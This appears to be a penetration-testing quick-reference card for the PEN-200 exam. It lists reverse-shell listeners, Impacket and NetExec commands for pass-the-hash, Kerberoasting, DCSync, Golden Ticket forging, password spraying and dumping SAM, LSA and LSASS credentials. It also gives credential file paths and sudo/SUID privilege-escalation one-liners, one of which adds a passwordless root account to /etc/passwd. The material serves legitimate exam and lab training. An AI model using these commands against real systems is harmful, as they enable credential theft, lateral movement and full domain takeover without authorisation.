
## ⚡ Quick Reference Card

> [!TLDR]
> **FIELD CARD**
> Use this section for fast recall when you already know what you are looking for.
>


### [ ] Essential Listeners

> [!EXAMPLE]
> **Essential Listeners**
>
```
nc -lvnp 4444                         # Basic
rlwrap nc -lvnp 4444                   # With readline (better history)
# Metasploit multi/handler:
use multi/handler; set payload windows/x64/shell_reverse_tcp
set LHOST tun0; set LPORT 4444; run -j

```


### [ ] Impacket Cheatsheet

> [!EXAMPLE]
> **Impacket Cheatsheet**
>
```
# Code execution:
psexec.py dom/user:pass@<TARGET_IP>                  # SYSTEM via SMB
wmiexec.py dom/user:pass@<TARGET_IP>                 # semi-interactive WMI
smbexec.py dom/user:pass@<TARGET_IP>                 # no binary on disk
atexec.py dom/user:pass@<TARGET_IP> "whoami"         # scheduled task exec

# Hash-based (PTH):
psexec.py dom/user@<TARGET_IP> -hashes :<NTLM_HASH>
wmiexec.py dom/user@<TARGET_IP> -hashes :<NTLM_HASH>
secretsdump.py dom/user@<TARGET_IP> -hashes :<NTLM_HASH>

# AD attacks:
GetUserSPNs.py dom/user:pass -dc-ip <DC_IP> -request      # Kerberoast
GetNPUsers.py dom/user:pass -dc-ip <DC_IP> -request        # AS-REP
secretsdump.py dom/user:pass@<DC_IP> -just-dc              # DCSync
lookupsid.py dom/user:pass@<TARGET_IP>                     # SID enum
addcomputer.py dom/user:pass -computer-name FAKE$          # add computer
getST.py -spn cifs/<TARGET_FQDN> -impersonate Admin dom/user:pass -dc-ip <DC_IP>  # S4U2Self
ticketer.py -nthash <KRBTGT_HASH> -domain-sid <SID> -domain dom Admin  # Golden

# MSSQL:
mssqlclient.py dom/user:pass@<TARGET_IP> -windows-auth
mssqlclient.py sa@<TARGET_IP>

```


### [ ] nxc (NetExec) Cheatsheet

> [!EXAMPLE]
> **nxc (NetExec) Cheatsheet**
>
```
# nxc (NetExec) — actively maintained, use nxc for all commands

nxc smb <TARGET_IP> -u user -p pass                          # Test creds
nxc smb <TARGET_IP> -u user -H <NTLM_HASH>                  # PTH
nxc smb <SUBNET>/24 -u user -p pass --continue-on-success    # Subnet spray
nxc smb <TARGET_IP> -u user -p pass --shares                 # Share enum
nxc smb <TARGET_IP> -u user -p pass --users                  # Domain users
nxc smb <TARGET_IP> -u user -p pass --groups                 # Groups
nxc smb <TARGET_IP> -u user -p pass --pass-pol               # Password policy
nxc smb <TARGET_IP> -u user -p pass --sam                    # Dump SAM
nxc smb <TARGET_IP> -u user -p pass --lsa                    # Dump LSA
nxc smb <TARGET_IP> -u user -p pass -M lsassy                # LSASS creds
nxc smb <TARGET_IP> -u user -p pass -M gpp_password          # GPP creds
nxc smb <TARGET_IP> -u user -p pass -x "whoami"              # CMD exec
nxc smb <TARGET_IP> -u user -p pass -X "whoami"              # PS exec
nxc winrm <TARGET_IP> -u user -p pass                        # Test WinRM
nxc mssql <TARGET_IP> -u sa -p pass --local-auth             # MSSQL test
nxc mssql <TARGET_IP> -u sa -p pass -q "SELECT @@version"    # MSSQL query
nxc mssql <TARGET_IP> -u sa -p pass --put-file /tmp/nc.exe C:\\Temp\\nc.exe  # Upload

```


### [ ] Key File Locations

> [!EXAMPLE]
> **Key File Locations**
>
```
LINUX — HIGH VALUE:
/etc/passwd, /etc/shadow             → hashes
/etc/crontab, /var/spool/cron/       → cron jobs
/home/*/.bash_history                → command history (GOLD)
/home/*/.ssh/id_rsa                  → private keys
/home/*/.ssh/authorized_keys         → can add your pubkey
/var/www/html/                       → web configs (DB creds!)
/opt/                                → custom apps
/tmp/, /dev/shm/                     → writable dirs
/proc/self/environ                   → environment vars

WINDOWS — HIGH VALUE:
C:\Windows\System32\config\SAM       → local hashes
C:\Windows\NTDS\ntds.dit             → AD hashes (DC)
C:\inetpub\wwwroot\web.config        → DB/app creds
C:\xampp\passwords.txt               → XAMPP creds
C:\ProgramData\                      → app configs
C:\Users\*\AppData\Local\Microsoft\Credentials\  → stored creds
%APPDATA%\...\PSReadLine\ConsoleHost_history.txt  → PS history (GOLD)
C:\Windows\Panther\unattend.xml      → autologon creds
C:\Windows\system32\sysprep\sysprep.xml → creds


```


### [ ] GTFObins Quick Reference

> [!EXAMPLE]
> **GTFObins Quick Reference**
>
```
# Check: https://gtfobins.github.io/

# Common SUID/sudo escalations:
find      → sudo find . -exec /bin/bash \; -p
python3   → python3 -c 'import os; os.execl("/bin/bash","bash","-p")'
perl      → perl -e 'exec "/bin/bash"'
ruby      → ruby -e 'exec "/bin/bash"'
awk       → awk 'BEGIN {system("/bin/bash")}'
nmap      → sudo nmap --interactive; !sh  (old nmap <5.20)
vim       → sudo vim -c ':!/bin/bash'
less      → sudo less /etc/hosts → !/bin/bash
man       → sudo man man → !/bin/bash
tar       → sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash
env       → sudo env /bin/bash
tee       → echo 'root2::0:0::/root:/bin/bash' | sudo tee -a /etc/passwd
cp        → sudo cp /bin/bash /tmp/; sudo chmod +s /tmp/bash; /tmp/bash -p

```


---

> **REMEMBER:**
>
> AD Set = Assumed Breach → Use provided creds immediately
>
> MSSQL → Always check xp_cmdshell + linked servers + UNC injection
>
> BloodHound shows the path → follow it
>
> Password reuse wins exams
>
> Screenshot every flag before moving on
>
> *PEN-200 v24+ | 2025-26 Edition | Enumerate everything. Try harder.*

---

